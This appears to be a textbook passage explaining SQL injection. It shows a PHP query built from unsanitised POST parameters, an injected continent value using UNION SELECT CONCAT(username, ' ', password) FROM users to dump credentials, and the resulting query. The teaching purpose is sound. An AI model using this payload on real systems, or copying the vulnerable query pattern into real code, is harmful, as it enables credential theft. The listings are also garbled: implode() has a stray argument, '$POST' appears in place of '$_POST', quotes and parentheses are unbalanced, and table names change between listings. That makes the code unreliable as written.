input: a list of languages called languages, and a continent name called continent. Both of them are passed directly into the query, and either could be used in an attack.

```
$languages = "" . implode("'", $_, $POST["languages"]) . "'";
$countries_query = "SELECT DISTINCT c.name
FROM countries c
JOIN languages l ON c.code = l.country_code
WHERE c.continent = ". $POST["continent"] . ""
AND l.language IN ("languages")
AND l.official = 'T'
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY c.name";
$rows = perform_query($countries_query);
```

# Example 15.27 SQL query containing user input

Let's devise an input for the continent parameter that causes the page to reveal private information. Suppose there's a table in the same database, named users, with columns username and password, and we want to extract all usernames and passwords from this table using SQL injection. Then, we could use the following input for $_POST["continent"] (line breaks are inserted for readability but need not be present in the actual value passed).

```
UNION SELECT CONCAT(username, ' ', password) FROM users
UNION SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = '
```

The attack takes advantage of a SQL operator called CONCAT that concatenates strings. We use it to merge the user name and password into a single column so that we can properly union the two queries together (they need to have the same number of columns).

This input, when inserted into the original results in the query shown in Example 15.28. The SQL commands inserted do three things: finish up the part of the query that is already specified, putting it in a state where we can add another query; add a UNION SELECT to access private data; and add another UNION SELECT to put the query in a state where the end of the original query is still valid SQL. When this input is submitted, we get a page with user names and passwords visible.

```
SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = ''
UNION SELECT CONCAT(username, ' ', password) FROM users
UNION SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = '
AND cl.language IN ("languages")
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY name
```